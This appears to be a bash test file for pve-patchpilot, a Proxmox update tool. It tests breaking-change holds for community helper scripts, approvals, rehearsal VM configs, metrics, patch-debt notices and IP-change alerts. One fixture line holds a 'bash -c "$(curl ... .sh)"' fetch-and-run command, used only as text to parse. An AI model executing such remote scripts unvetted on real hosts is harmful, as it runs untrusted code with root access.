eq "helper review: the ack still holds when the cooldown commit moved on" "0|0|0" "$(hr3 'oldpvesha00000 oldcoresha00000' "$HTOK" risky newpvesha111111)"
eq "helper review: same findings next night -> same token (one notice, not one per night)" "$HTOK" "$(hr 'oldpvesha00000 oldcoresha00000' '' risky newpvesha222222 | cut -d'|' -f4)"

echo "== breaking changes of the community scripts (breaking.py)"
BRKF=$PP_FIXTURES/breaking
brk_at() { TZ=UTC date -d "$1" +%s; }
brk() { # NAMES SINCE ASOF ACKS [LIST FEED...] -> breaking.py's answer; "now" is 25 Dec 2026, 12:00, three days after ASOF's default
    local n=$1 s=$2 a=${3:-2026-12-22 12:00} k=$4; shift 4; [ $# -gt 0 ] || set -- "$BRKF/list.json" "$BRKF/feed.rss"
    TZ=UTC python3 -I "$LIB/breaking.py" check "$n" "$(brk_at "$s")" "$(brk_at "$a")" "$(brk_at '2026-12-25 12:00')" "$k" "$@" 2>/dev/null; echo "rc=$?"
}
brk1() { brk "$@" | sed -n '1p;$p' | paste -sd'|' | tr '\t' ' '; }   # the first line and the exit code only
eq "breaking: a new one -> hold, with what it is about, the steps and the link" \
"hold	pr20103	-
breaking change in the community scripts: App is now called Apple (7 Dec 2026)
  App was renamed upstream; the update keeps your data.
  Before the update: Change your own cron jobs that call app
  Before the update: Answer \"yes\" to the question about C:\\temp
  https://github.com/community-scripts/ProxmoxVE/pull/20103
rc=0" "$(brk app 2026-12-01 '' '')"
eq "breaking: approved, and in the scripts that run now -> ok"  "ok pr20103 -|rc=0"   "$(brk1 app 2026-12-01 '' 'pr1 pr20103')"
eq "breaking: the scripts of the last run had it already"      "none - -|rc=0"       "$(brk1 app 2026-12-10 '' '')"
eq "breaking: another app"                                     "none - -|rc=0"       "$(brk1 apple 2026-12-01 '' '')"
eq "breaking: an app has two names; case does not matter"      "hold pr20103 -|rc=0" "$(brk1 x,APP 2026-12-01 '' '')"
eq "breaking: not in the scripts yet -> hold, with the time they have it; approved -> later" \
   "hold pr20103 $(brk_at '2026-12-25 14:32')|rc=0 later pr20103 $(brk_at '2026-12-25 14:32')|rc=0" \
   "$(brk1 app 2026-12-01 '2026-12-07 17:59' '') $(brk1 app 2026-12-01 '2026-12-07 17:59' pr20103)"
eq "breaking: a longer absence -> several, oldest first" \
"hold	pr20050 pr20103	-
2 breaking changes in the community scripts
  - Move three scripts (the old ones) to the new engine (25 Aug 2026)
    https://github.com/community-scripts/ProxmoxVE/pull/20050
  - App is now called Apple (7 Dec 2026)
    App was renamed upstream; the update keeps your data.
    Before the update: Change your own cron jobs that call app
    Before the update: Answer \"yes\" to the question about C:\\temp
    https://github.com/community-scripts/ProxmoxVE/pull/20103
rc=0" "$(brk app 2026-08-01 '' '')"
eq "breaking: ...of which one is approved -> only the other waits" "hold pr20103 -|rc=0" "$(brk1 app 2026-08-01 '' pr20050)"
eq "breaking: before the list begins -> the app's own feed, back to its first one" "feed - -|rc=0 hold pr333 pr20050 pr20103 -|rc=0" \
   "$(brk1 app 2024-01-01 '' '') $(brk1 app 2024-01-01 '' '' "$BRKF/list.json" --own "$BRKF/feed-app.rss")"
eq "breaking: an app without any: its own feed is empty, that is fine" "none - -|rc=0" \
   "$(brk1 quiet 2024-01-01 '' '' "$BRKF/list.json" --own <(echo '<rss><channel></channel></rss>'))"
eq "breaking: one that stops unattended updates; a link to somewhere else is not shown" \
"hold	pr20104	-
breaking change in the community scripts: Blocker: new database (critical, 8 Dec 2026)
  The project itself stops unattended updates for this one.
rc=0" "$(brk blocker 2026-12-01 '' '')"
eq "breaking: no number, no date: held all the same, under a token of its own; control characters go" \
   "breaking change in the community scripts: By hand (no date)|1|ok" \
   "$(brk nonumber 2026-12-24 '' '' | sed -n 2p)|$(brk nonumber 2026-12-24 '' '' | head -n 1 | grep -cE $'^hold\tbc[0-9a-f]{8}\t-$')|$(brk1 nonumber 2026-12-24 '' "$(brk nonumber 2026-12-24 '' '' | head -n 1 | cut -f2)" | cut -d' ' -f1)"
eq "breaking: the scripts of one moment have a change or they don't, whether they ran last time or run tonight" "none ok|hold later|hold later" \
   "$(for t in '2026-12-07 20:31:00' '2026-12-07 20:30:59' '2026-12-07 20:30:00'; do
        echo "$(brk1 app "$t" '' '' | cut -d' ' -f1) $(brk1 app 2026-12-01 "$t" pr20103 | cut -d' ' -f1)"; done | paste -sd'|')"
eq "breaking: not the lists they should be -> rc 1, never \"nothing new\"" "rc=1 rc=1 rc=1 rc=1 rc=1 rc=1" \
   "$(for l in '<html>' '{"error":"x"}' '[{"id":1}]'; do brk app 2026-12-01 '' '' <(echo "$l") "$BRKF/feed.rss"; done | paste -sd' ') $(for f in '<html>' '<rss><channel></channel></rss>' '<!DOCTYPE r [<!ENTITY a "b">]><rss><channel></channel></rss>'; do brk app 2026-12-01 '' '' "$BRKF/list.json" <(echo "$f"); done | paste -sd' ')"
eq "breaking: an item that names no script -> rc 1" "rc=1" "$(brk app 2026-12-01 '' '' "$BRKF/list.json" <(sed 's/Affected script: other/For: other/' "$BRKF/feed.rss"))"
eq "breaking: long texts are cut" "1 1" "$(brk app 2026-12-01 '' '' <(python3 -I -c 'import json, sys; d = json.load(open(sys.argv[1])); d[0]["summary"] = "x" * 5000; d[0]["pre_update_steps"] = ["y" * 5000] * 50; print(json.dumps(d))' "$BRKF/list.json") "$BRKF/feed.rss" |
        awk 'length($0) > 700 {l = 1} /Before the update/ {n++} END {print (l ? 0 : 1), (n == 10)}')"

echo "== breaking changes: which scripts ran last on a guest (updates.sh)"
eq "update_names: 2026 format, legacy, renamed app, Alpine, none" "homarr|uptimekuma|scanopy,netvisor|alpine-redis,redis|" \
   "$(update_names <"$PP_FIXTURES/helper/update-2026.txt")|$(update_names <"$PP_FIXTURES/helper/update-legacy.txt")|$(printf 'export SCRIPT_SLUG="scanopy"\nexport UPDATE_SCRIPT_NAME="netvisor"\n' | update_names)|$(echo 'bash -c "$(curl -fsSL https://x/ct/alpine-redis.sh)"' | update_names)|$(update_names </dev/null)"
brk_since() { # version-file-epoch [state-file-epoch [asof]] -> helper_since, as a difference to now in hours
    ( PP_STATE_DIR=$(mktemp -d); V=$1; HELPER_COOLDOWN_DAYS=3 HELPER_REPO=o/app HELPER_VERSION_FILE=""; gsh() { echo "$V"; }
      [ -z "${2:-}" ] || { mkdir "$PP_STATE_DIR/helper"; printf 'pvesha coresha\n%s' "${3:+asof=$3$'\n'}" >"$PP_STATE_DIR/helper/100.sha"; touch -d "@$2" "$PP_STATE_DIR/helper/100.sha"; }
      echo $(( ($(date +%s) + 5 - $(helper_since 100)) / 3600 )); rm -rf "$PP_STATE_DIR" )
}
BRKN=$(date +%s)
eq "helper_since: the last run noted it; a state file of 0.4 and older: its date minus the delay" "200 172" \
   "$(brk_since $((BRKN - 101 * 3600)) $((BRKN - 100 * 3600)) $((BRKN - 200 * 3600))) $(brk_since $((BRKN - 101 * 3600)) $((BRKN - 100 * 3600)))"
eq "helper_since: updated by hand after that, or never by pve-patchpilot -> the scripts of that hour" "11 11" \
   "$(brk_since $((BRKN - 10 * 3600)) $((BRKN - 100 * 3600)) $((BRKN - 200 * 3600))) $(brk_since $((BRKN - 10 * 3600)))"
eq "helper_since: a version file without a real date, or none -> 30 days" "720 720 720" "$(brk_since 499162500) $(brk_since 0) $(brk_since '')"
eq "a list that can't be read: wait, wait, wait, then go on without it; a failure long ago does not count; dry run: nothing noted" "0 0 0 1|0|0 none" \
   "$( PP_STATE_DIR=$(mktemp -d); DRY_RUN=0; T0=$BRKN; date() { echo $((T0 + D * 86400)); }
       for D in 0 1 2 3; do breaking_wait; echo $?; done | paste -sd' ' | tr '\n' '|'; D=20; breaking_wait; printf '%s|' $?
       rm -rf "$PP_STATE_DIR/helper"; DRY_RUN=1; breaking_wait; echo "$? $(ls "$PP_STATE_DIR/helper" 2>/dev/null || echo none)"; rm -rf "$PP_STATE_DIR" )"

echo "== breaking changes: in the pipeline (app_step)"
brk_lists() { # DIR PR/DAYS-AGO/ACTION... -> DIR/list and DIR/feed for the app "app", and an old one of another app
    local d=$1 x pr days act t j="" f=""; shift
    for x in "$@"; do IFS=/ read -r pr days act <<<"$x"; t=$((BRKN - days * 86400))
        j+="${j:+,}{\"slug\":\"app\",\"pr_number\":$pr,\"pr_url\":\"https://github.com/community-scripts/ProxmoxVE/pull/$pr\",\"pr_title\":\"Change $pr\",\"summary\":\"Look.\",\"severity\":\"warning\",\"merged_at\":\"$(date -u -d "@$t" '+%F %T.000Z')\",\"action\":\"$act\",\"pre_update_steps\":[\"Do $pr\"]}"; done
    echo "[$j]" >"$d/list"; echo "<rss><channel><item><title>Old (z)</title><guid>https://github.com/community-scripts/ProxmoxVE/pull/1</guid><pubDate>$(date -uR -d '-200 days')</pubDate><description>Affected script: z. Severity: warning.</description></item></channel></rss>" >"$d/feed"
}
brk_app() { # PHASE APPROVED "PR/DAYS/ACTION ..." [name=value ...] -> "rc|APP_LOG|held: kind value ...|script: force-flag|downloads"
    ( RUN_DIR=$(mktemp -d); PP_STATE_DIR=$(mktemp -d); APP_LOG="" APP_CHANGED=0 GL=CT DRY_RUN=0 HELPER_REPO=o/app HELPER_VERSION_FILE="" HELPER_SOURCE=cooldown HELPER_COOLDOWN_DAYS=3
      HELPER_REVIEW=0 HELPER_BREAKING=1 HELPER_ACK="" APP_MAJOR_GUARD=1 LATEST=v1.1.0 AGE=10 SITE=up REVIEW=0 p=$1 a=$2 l=$3; shift 3; for x in "$@"; do printf -v "${x%%=*}" '%s' "${x#*=}"; done
      echo 1.0.0 >"$RUN_DIR/v"; : >"$RUN_DIR/n"; brk_lists "$RUN_DIR" $l; [ -z "$a" ] || printf '1\thelper-breaking\t102\t%s\tcli\n' "$a" >"$PP_STATE_DIR/approved.tsv"
      log() { :; }; notify_due() { return 0; }; gh_latest_tag() { echo "$LATEST"; }; helper_version() { cat "$RUN_DIR/v"; }; gh_commit_before() { echo "c$2"; }
      helper_review() { HR_SUMMARY=x HR_ACK="protok " HR_NEW="p c" HR_INFO=""; return "$REVIEW"; }
      curl() { local o=""; while [ $# -gt 0 ]; do case $1 in -o) o=$2; shift ;; https://*) u=$1 ;; esac; shift; done; echo "${u##*/api}" >>"$RUN_DIR/n"; [ "$SITE" = up ] || return 22
               case $u in */rss) cp "$RUN_DIR/feed" "$o" ;; */breaking-changes) cp "$RUN_DIR/list" "$o" ;; *) echo '<rss><channel></channel></rss>' >"$o" ;; esac; }
      gsh() { case $2 in *"cat /usr/bin/update"*) echo 'export SCRIPT_SLUG="app"' ;; *"stat -Lc"*) echo $((BRKN - AGE * 86400)) ;;
                  *var_force_breaking_update*) echo 1.1.0 >"$RUN_DIR/v"; echo "${@: -1}" >"$RUN_DIR/ran" ;; esac; }
      [ -z "${BEFORE:-}" ] || eval "$BEFORE"; app_step 102 beta helper "$p" >/dev/null 2>&1; r=$?
      printf '%s|%s|%s|%s|%s' "$r" "$APP_LOG" "$(cut -f2,4 "$RUN_DIR/held" 2>/dev/null | tr '\t' ' ' | paste -sd,)" "$(cat "$RUN_DIR/ran" 2>/dev/null)" "$(paste -sd' ' "$RUN_DIR/n")"
      [ -z "${AFTER:-}" ] || eval "$AFTER"; rm -rf "$RUN_DIR" "$PP_STATE_DIR" )
}
eq "app: nothing announced -> updated; two downloads; the scripts' own stop is off" "0|helper: 1.0.0 -> 1.1.0; ||1|/breaking-changes /breaking-changes/rss" "$(brk_app apply '' '')"
eq "app: a breaking change since the last run -> held, not run" "0|helper: 1.0.0 -> v1.1.0 blocked (breaking change pr7); |helper-breaking pr7||" "$(brk_app apply '' '7/5/warn' | cut -d'|' -f1-4)|"
eq "app: ...the dry run says the same" "0|helper: 1.0.0 -> v1.1.0 blocked (breaking change pr7); |helper-breaking pr7|" "$(brk_app plan '' '7/5/warn' | cut -d'|' -f1-4)"
eq "app: ...approved -> it runs, also if the project stops unattended updates" "0|helper: 1.0.0 -> 1.1.0; ||1 0|helper: 1.0.0 -> 1.1.0; ||1" "$(brk_app apply pr7 '7/5/warn' | cut -d'|' -f1-4) $(brk_app apply pr7 '7/5/block' | cut -d'|' -f1-4)"
eq "app: ...approved with HELPER_ACK" "0|helper: 1.0.0 -> 1.1.0; ||1" "$(brk_app apply '' '7/5/warn' 'HELPER_ACK=x pr7' | cut -d'|' -f1-4)"
eq "app: an older one was in the last run's scripts" "0|helper: 1.0.0 -> 1.1.0; ||1" "$(brk_app apply '' '7/12/warn' | cut -d'|' -f1-4)"
eq "app: approved for two, a third one comes -> only that one waits" "0|helper: 1.0.0 -> v1.1.0 blocked (breaking change pr9); |helper-breaking pr9|" "$(brk_app apply 'pr7 pr8' '7/8/warn 8/6/warn 9/5/warn' | cut -d'|' -f1-4)"
eq "app: too new for the delay -> held at once; approved -> it waits for the scripts that have it" \
   "0|helper: 1.0.0 -> v1.1.0 blocked (breaking change pr7); |helper-breaking pr7| 0|helper: 1.0.0 -> v1.1.0 blocked (pr7 approved, in the scripts from $(date -d "@$((BRKN + 2 * 86400 + 60))" '+%F %H:%M') on); ||" \
   "$(brk_app apply '' '7/1/warn' | cut -d'|' -f1-4) $(brk_app apply pr7 '7/1/warn' | cut -d'|' -f1-4)"
eq "app: HELPER_SOURCE=upstream runs today's scripts: no delay" "0|helper: 1.0.0 -> 1.1.0; ||1" "$(brk_app apply pr7 '7/1/warn' HELPER_SOURCE=upstream | cut -d'|' -f1-4)"
eq "app: a new major and a breaking change: both asked the same night" "0|helper: 1.0.0 -> v2.0.0 blocked (major, breaking change pr7); |helper-major v2.0.0,helper-breaking pr7|" "$(brk_app apply '' '7/5/warn' LATEST=v2.0.0 | cut -d'|' -f1-4)"
eq "app: script changes to review: asked the same night too; not in a dry run, not for scripts that don't have the change yet" \
   "helper-breaking pr7,helper-review protok|helper-breaking pr7|helper-breaking pr7" \
   "$(brk_app apply '' '7/5/warn' REVIEW=1 | cut -d'|' -f3)|$(brk_app plan '' '7/5/warn' REVIEW=1 | cut -d'|' -f3)|$(brk_app apply '' '7/1/warn' REVIEW=1 | cut -d'|' -f3)"
eq "app: the last run is longer ago than the list goes back -> the app's own feed" "/breaking-changes /breaking-changes/rss /breaking-changes/rss?slug=app" "$(brk_app apply '' '' AGE=300 | cut -d'|' -f5)"
eq "app: HELPER_BREAKING=0 -> not asked, and the scripts' own stop stays" "0|helper: 1.0.0 -> 1.1.0; ||0|" "$(brk_app apply '' '7/5/warn' HELPER_BREAKING=0)"
eq "app: the list can't be read -> not tonight" "0|helper: 1.0.0 -> v1.1.0 blocked (the list of breaking changes is not readable, next run tries again); ||" "$(brk_app apply '' '7/5/warn' SITE=down | cut -d'|' -f1-4)"
eq "app: ...for the third day -> it goes on, says so, and leaves the scripts' own check on" "0|helper: 1.0.0 -> 1.1.0; ||0|1" \
   "$(brk_app apply '' '7/5/warn' SITE=down 'BEFORE=mkdir "$PP_STATE_DIR/helper"; echo "$((BRKN - 3 * 86400)) $((BRKN - 86400))" >"$PP_STATE_DIR/helper/list-unreadable"' \
          'AFTER=printf "|%s" "$(grep -c "go ahead without that check" "$RUN_DIR/notices")"' | cut -d'|' -f1-4,6)"
eq "app: readable again -> the count starts anew" "none" "$(brk_app apply '' '' 'BEFORE=mkdir "$PP_STATE_DIR/helper"; echo "1 2" >"$PP_STATE_DIR/helper/list-unreadable"' \
          'AFTER=printf "|%s" "$(ls "$PP_STATE_DIR/helper" | grep unreadable || echo none)"' | cut -d'|' -f6)"
eq "app: a good run notes the moment of its scripts, for the next time" "p c|asof=1" "$(brk_app apply '' '' 'AFTER=printf "|%s" "$(sed "s/=.*/=$(( ($(tail -n 1 "$PP_STATE_DIR/helper/102.sha" | cut -d= -f2) - BRKN + 3 * 86400) / 60 == 0 ))/" "$PP_STATE_DIR/helper/102.sha" | paste -sd"|")"' | cut -d'|' -f6-7)"
eq "app: the notice says what, what to do first, when, and how to let it go ahead" \
"- CT102 beta: breaking change in the community scripts: Change 7 ($(date -d "@$((BRKN - 86400))" '+%-d %b %Y')). Have a look before o/app v1.1.0 is installed (installed: 1.0.0).
  Look.
  Before the update: Do 7
  https://github.com/community-scripts/ProxmoxVE/pull/7
  The scripts are used with a delay of 3 days (HELPER_COOLDOWN_DAYS) and contain this from $(date -d "@$((BRKN + 2 * 86400 + 60))" '+%F %H:%M') on. The update waits until then, also once you approved it.
Approve: pve-patchpilot approve $(held_id helper-breaking 102 pr7) (no reminders for a week: pve-patchpilot snooze $(held_id helper-breaking 102 pr7))" "$(brk_app apply '' '7/1/warn' 'AFTER=printf "\n"; cat "$RUN_DIR/notices"' | tail -n +2)"
AP=$( PP_STATE_DIR=$(mktemp -d); log() { :; }; notify() { echo "NOTIFY $3"; }; QUARANTINE_DAYS=14
      for x in "a1b2c3|$(date -d '+2 days' '+%F 18:24')" "a1b2c4|$(date -d '-2 days' '+%F 18:24')"; do
          printf '%s\thelper-breaking\t102\tpr7\tk\t1\t1\tCT102 beta\tCT102 beta: Change 7 //   Do 7 //   The scripts %s %s on. The update waits.\n' "${x%%|*}" "$BRK_SINCE_WHEN" "${x#*|}" >>"$PP_STATE_DIR/held.tsv"; done
      cmd_held a1b2c3; cmd_approve a1b2c3 | tail -n 1; cmd_approve a1b2c4 | tail -n 1; cmd_held 123456; echo "rc=$?"; rm -rf "$PP_STATE_DIR" )
eq "held ID shows all of it; approve says when it goes ahead: not before the scripts have the change" \
"CT102 beta: Change 7
  Do 7
  The scripts contain this from $(date -d '+2 days' '+%F 18:24') on. The update waits.
Let it go ahead: pve-patchpilot approve a1b2c3   No reminders for a week: pve-patchpilot snooze a1b2c3
It goes ahead with the first run after $(date -d '+2 days' '+%F 18:24').
It goes ahead with the next run (now: pve-patchpilot guests --guest 102).
nothing waits under 123456 (pve-patchpilot held lists what does)
rc=1" "$AP"

echo "== rehearsal clone config (VM)"
RQ=$(printf '%s\n' 'agent: 1' 'bios: ovmf' 'boot: order=scsi0' 'cores: 2' 'efidisk0: local-lvm:vm-905-disk-1,efitype=4m,size=4M' \
    'hostpci0: 0000:01:00.0' 'ide2: local-lvm:vm-905-cloudinit,media=cdrom' 'ide0: local:iso/x.iso,media=cdrom,size=1G' 'ipconfig0: ip=dhcp' \
    'cicustom: user=local:snippets/x.yaml' 'memory: 2048' 'meta: creation-qemu=9' 'name: pp-vm' 'net0: virtio=AA:BB,bridge=vmbr0' \
    'onboot: 1' 'scsi0: local-lvm:vm-905-disk-0,iothread=1,size=8G' 'scsihw: virtio-scsi-single' 'serial0: socket' \
    'smbios1: uuid=1111' 'tpmstate0: local-lvm:vm-905-disk-2,size=4M,version=v2.0' 'usb0: host=1-2' 'vmgenid: 2222' '[snap2]' 'net1: x' |
    TAG_PREFIX=patchpilot rh_config_qemu 905 9999 pp-vm)
eq "VM rehearsal config: disks renamed (incl. EFI/TPM)" "efidisk0: local-lvm:vm-9999-disk-1,efitype=4m,size=4M|scsi0: local-lvm:vm-9999-disk-0,iothread=1,size=8G|tpmstate0: local-lvm:vm-9999-disk-2,size=4M,version=v2.0" "$(grep -E '^(scsi0|efidisk0|tpmstate0):' <<<"$RQ" | sort | paste -sd'|')"
eq "VM rehearsal config: no network, passthrough, cloud-init, cdrom, identity" "" "$(grep -E '^(net|hostpci|usb|ide|ipconfig|cicustom|smbios1|vmgenid|meta|onboot: 1)' <<<"$RQ")"
eq "VM rehearsal config: kept" "6" "$(grep -cE '^(agent|bios|boot|cores|memory|serial0): ' <<<"$RQ")"
eq "VM rehearsal config: identity" "name: pp-vm-rehearsal|onboot: 0|tags: patchpilot-rehearsal;patchpilot-exclude" "$(grep -E '^(name|onboot|tags):' <<<"$RQ" | paste -sd'|')"

echo "== metrics + patch debt"
MR=$(mktemp); printf '%s\n' 'ct=100 name=alpha status=updated pkgs=12 sec=3 apps="" snap=x' 'vm=900 name="vm dns" status=rolled-back reason="health: a \"b\"" pkgs=4 sec=1' 'ct=101 name=x status=skipped reason=template' >"$MR"
MT=$(metrics_text guests "$MR" 1796100000)
eq "metrics: last run"        'pve_patchpilot_last_run_timestamp_seconds{run="guests"} 1796100000' "$(grep '^pve_patchpilot_last_run' <<<"$MT")"
eq "metrics: counts"          'pve_patchpilot_run_guests{run="guests",status="rolled-back"} 1|pve_patchpilot_run_guests{run="guests",status="skipped"} 1|pve_patchpilot_run_guests{run="guests",status="updated"} 1' "$(grep '^pve_patchpilot_run_guests' <<<"$MT" | paste -sd'|')"
eq "metrics: per guest, labels escaped" 'pve_patchpilot_guest_status{id="900",kind="vm",name="vm dns",status="rolled-back"} 1' "$(grep 'guest_status{id="900"' <<<"$MT")"
eq "metrics: pending + security" 'pve_patchpilot_guest_pending_updates{id="100",name="alpha"} 12|pve_patchpilot_guest_security_updates{id="100",name="alpha"} 3' "$(grep -E 'guest_(pending|security)_updates\{id="100"' <<<"$MT" | paste -sd'|')"
eq "metrics: every line is valid exposition format" "0" "$(grep -vcE '^(# (HELP|TYPE) pve_patchpilot_[a-z_]+ .+|pve_patchpilot_[a-z_]+(\{[^}]*\})? [0-9.]+)$' <<<"$MT")"
# one file for all runs: a host run, then a stopped-guests run, keep the nightly guests run's series
eq "metrics: last success only for updated/ok guests" 'pve_patchpilot_guest_last_success_timestamp_seconds{id="100",name="alpha"} 1796100000' \
   "$(grep '^pve_patchpilot_guest_last_success' <<<"$MT" | paste -sd'|')"
MP=$(mktemp); printf '%s\n' "$MT" >"$MP"; HR=$(mktemp); echo 'host=pve status=ok pkgs=3 sec=0 reboot=0 kernel_running=7.0.14-35-pve kernel_newest=7.0.14-36-pve' >"$HR"
metrics_text host "$HR" 1796200000 "$MP" "100 102 103 900" >"$MP.new" && mv "$MP.new" "$MP"
eq "metrics: host run writes its own status, updates and kernel state" \
   'pve_patchpilot_host_status{host="pve",status="ok"} 1|pve_patchpilot_host_pending_updates{host="pve"} 3|pve_patchpilot_host_security_updates{host="pve"} 0|pve_patchpilot_host_kernel_outdated{host="pve"} 1' \
   "$(grep '^pve_patchpilot_host_' "$MP" | paste -sd'|')"
eq "metrics merge: host run keeps the guests run's timestamp and counts" \
   'pve_patchpilot_last_run_timestamp_seconds{run="host"} 1796200000|pve_patchpilot_last_run_timestamp_seconds{run="guests"} 1796100000|3' \
   "$(grep '^pve_patchpilot_last_run' "$MP" | paste -sd'|')|$(grep -c '^pve_patchpilot_run_guests{run="guests"' "$MP")"
eq "metrics merge: per-guest series of the guests run kept (only guests that still exist: 101 is gone)" \
   'id="100" id="900"' "$(grep '^pve_patchpilot_guest_status' "$MP" | grep -o 'id="[0-9]*"' | paste -sd' ')"
echo 'vm=900 name="vm dns" status=updated pkgs=2 sec=0' >"$HR"
metrics_text stopped-guests "$HR" 1796300000 "$MP" "" >"$MP.new" && mv "$MP.new" "$MP"
eq "metrics merge: stopped-guests run replaces its guest, keeps the rest (no known ids: nothing dropped)" \
   'id="900" status="updated"|id="100" status="updated"|3' \
   "$(grep '^pve_patchpilot_guest_status' "$MP" | grep -oE 'id="[0-9]+"|status="updated"' | paste -sd' ' | sed 's/ id/|id/g')|$(grep -c '^pve_patchpilot_last_run' "$MP")"
eq "metrics merge: one HELP/TYPE per family, every line valid exposition format" "10|0" \
   "$(grep -c '^# HELP' "$MP")|$(grep -vcE '^(# (HELP|TYPE) pve_patchpilot_[a-z_]+ .+|pve_patchpilot_[a-z_]+(\{[^}]*\})? [0-9.]+)$' "$MP")"
eq "metrics merge: host series kept by a guests run, guest 900's first success recorded" \
   '4|pve_patchpilot_guest_last_success_timestamp_seconds{id="900",name="vm dns"} 1796300000' \
   "$(grep -c '^pve_patchpilot_host_' "$MP")|$(grep 'last_success.*id="900"' "$MP")"
echo 'ct=100 name=alpha status=rolled-back reason=x pkgs=1 sec=0' >"$HR"
metrics_text guests "$HR" 1796400000 "$MP" "100 900" >"$MP.new" && mv "$MP.new" "$MP"
eq "metrics merge: a failed run keeps the guest's earlier success time, its status is new" \
   'pve_patchpilot_guest_last_success_timestamp_seconds{id="100",name="alpha"} 1796100000|rolled-back' \
   "$(grep 'last_success.*id="100"' "$MP")|$(grep 'guest_status{id="100"' "$MP" | grep -o 'rolled-back')"
echo 'ct=100 name=alpha status=ok pkgs=0 sec=0 os="updates may be missing: no DNS"' >"$HR"
eq "metrics: a guest that could not look for its updates: no new success either" \
   'pve_patchpilot_guest_last_success_timestamp_seconds{id="100",name="alpha"} 1796100000' \
   "$(metrics_text guests "$HR" 1796500000 "$MP" "100 900" | grep 'last_success.*id="100"')"
echo 'ct=100 name=alpha status=ok pkgs=0 sec=0 os="not updated: no apt, dnf/yum or apk in Arch Linux"' >"$HR"
eq "metrics: an OS pve-patchpilot can't update (said elsewhere) is no permanent alarm" "1796500000" \
   "$(metrics_text guests "$HR" 1796500000 "$MP" "100 900" | sed -n 's/.*last_success.*id="100".* //p')"
rm -f "$MP" "$HR"
DS=$(mktemp); rm -f "$DS"; D0=1796100000
printf '%s\n' 'ct=104 name=old status=notify-only pkgs=9 sec=2 apps=""' 'ct=100 name=alpha status=updated pkgs=1 sec=1' >"$MR"
eq "patch debt: first sight, no notice yet" "" "$(patch_debt "$MR" "$DS" "$D0" 14)"
eq "patch debt: state records the waiting guest only" "CT104" "$(cut -f1 "$DS" | paste -sd' ')"
eq "patch debt: 15 days later -> notice" "patch-debt:CT104|CT104 old: 2 security update(s) waiting for 15 days (notify-only); this guest is not getting security fixes" "$(patch_debt "$MR" "$DS" $((D0 + 15 * 86400)) 14 | tr '\t' '|')"
printf '%s\n' 'ct=104 name=old status=updated pkgs=9 sec=2' >"$MR"
eq "patch debt: installed -> cleared" "|0" "$(patch_debt "$MR" "$DS" $((D0 + 16 * 86400)) 14)|$(grep -c . "$DS")"
printf '%s\n' 'ct=104 name=old status=ok pkgs=0 sec=1 sec_held=1 held="openssl=3.0.15"' >"$MR"
patch_debt "$MR" "$DS" "$D0" 14 >/dev/null
eq "patch debt: ok, but the security update was quarantined -> still waiting, notice after 15 days" \
   "patch-debt:CT104|CT104 old: 1 security update(s) waiting for 15 days (held: quarantined); this guest is not getting security fixes" \
   "$(patch_debt "$MR" "$DS" $((D0 + 15 * 86400)) 14 | tr '\t' '|')"
printf '%s\n' 'ct=104 name=old status=ok pkgs=0 sec=0 sec_held=2 os="updates may be missing: 5 package(s) could not be downloaded, nothing was installed: no DNS"' >"$MR"
eq "patch debt: security updates that can't be downloaded keep waiting" "2 security update(s) waiting for 15 days (could not be downloaded)" \
   "$(patch_debt "$MR" "$DS" $((D0 + 15 * 86400)) 14 | grep -oE '[0-9]+ security.*\)')"
printf '%s\n' 'ct=104 name=old status=updated pkgs=1 sec=1' >"$MR"
eq "patch debt: quarantine over, installed -> cleared" "|0" "$(patch_debt "$MR" "$DS" $((D0 + 16 * 86400)) 14)|$(grep -c . "$DS")"
rm -f "$MR" "$DS"

echo "== address watch"
eq "addr_mode: LXC dhcp"        dhcp   "$(printf '%s\n' 'arch: amd64' 'net0: name=eth0,bridge=vmbr0,hwaddr=BC:24:11:00:00:0A,ip=dhcp,ip6=dhcp,type=veth' | addr_mode)"
eq "addr_mode: LXC static"      static "$(printf '%s\n' 'net0: name=eth0,bridge=vmbr0,gw=192.168.10.1,hwaddr=BC:24:11:00:00:0A,ip=192.168.10.4/24,ip6=dhcp,type=veth' | addr_mode)"
eq "addr_mode: ip6=dhcp alone is not dhcp" static "$(printf '%s\n' 'net0: name=eth0,ip=10.0.0.5/24,ip6=dhcp' | addr_mode)"
eq "addr_mode: one dhcp nic wins" dhcp "$(printf '%s\n' 'net0: name=eth0,ip=10.0.0.5/24' 'net1: name=eth1,ip=dhcp,type=veth' | addr_mode)"
eq "addr_mode: VM cloud-init dhcp" dhcp "$(printf '%s\n' 'net0: virtio=BC:24:11:00:00:01,bridge=vmbr0' 'ipconfig0: ip=dhcp' | addr_mode)"
eq "addr_mode: VM without ipconfig -> unknown" "" "$(printf '%s\n' 'net0: virtio=BC:24:11:00:00:01,bridge=vmbr0' | addr_mode)"
eq "addr_mode: LXC ip=manual -> unknown" "" "$(printf '%s\n' 'net0: name=eth0,ip=manual' | addr_mode)"
AS=$(mktemp); rm -f "$AS"; A0=1796100000
eq "ip watch: first sight, no notice" "" "$(printf 'CT102\tbeta\t192.168.10.130\tdhcp\nCT103\tdns\t192.168.10.2\tstatic\nVM200\tvm\t10.0.0.9\t\n' | ip_watch "$AS" "$A0")"
eq "ip watch: state has all three" "CT102 CT103 VM200" "$(cut -f1 "$AS" | paste -sd' ')"
eq "ip watch: unchanged -> nothing" "" "$(printf 'CT102\tbeta\t192.168.10.130\tdhcp\n' | ip_watch "$AS" $((A0 + 86400)))"
eq "ip watch: DHCP guest moved -> notice" "ip-change:CT102:$((A0 + 2 * 86400))|CT102 beta: address changed 192.168.10.130 -> 192.168.10.134. It gets its address by DHCP, so it can move again after a reboot and links or bookmarks to it break: give it a fixed address or a DHCP reservation on the router" \
   "$(printf 'CT102\tbeta\t192.168.10.134\tdhcp\n' | ip_watch "$AS" $((A0 + 2 * 86400)) | tr '\t' '|')"
eq "ip watch: change recorded (time, previous)" "192.168.10.134|$((A0 + 2 * 86400))|192.168.10.130" "$(awk -F'\t' '$1=="CT102"{print $2"|"$4"|"$5}' "$AS")"
eq "ip watch: static change is deliberate -> no notice" "" "$(printf 'CT103\tdns\t192.168.10.9\tstatic\n' | ip_watch "$AS" $((A0 + 3 * 86400)))"
eq "ip watch: unknown mode -> softer notice" "ip-change:VM200:$((A0 + 3 * 86400))" "$(printf 'VM200\tvm\t10.0.0.10\t\n' | ip_watch "$AS" $((A0 + 3 * 86400)) | cut -f1)"
eq "ip watch: no address this time keeps the entry" "192.168.10.134" "$(printf 'CT102\tbeta\t\tdhcp\n' | ip_watch "$AS" $((A0 + 4 * 86400)) >/dev/null; awk -F'\t' '$1=="CT102"{print $2}' "$AS")"
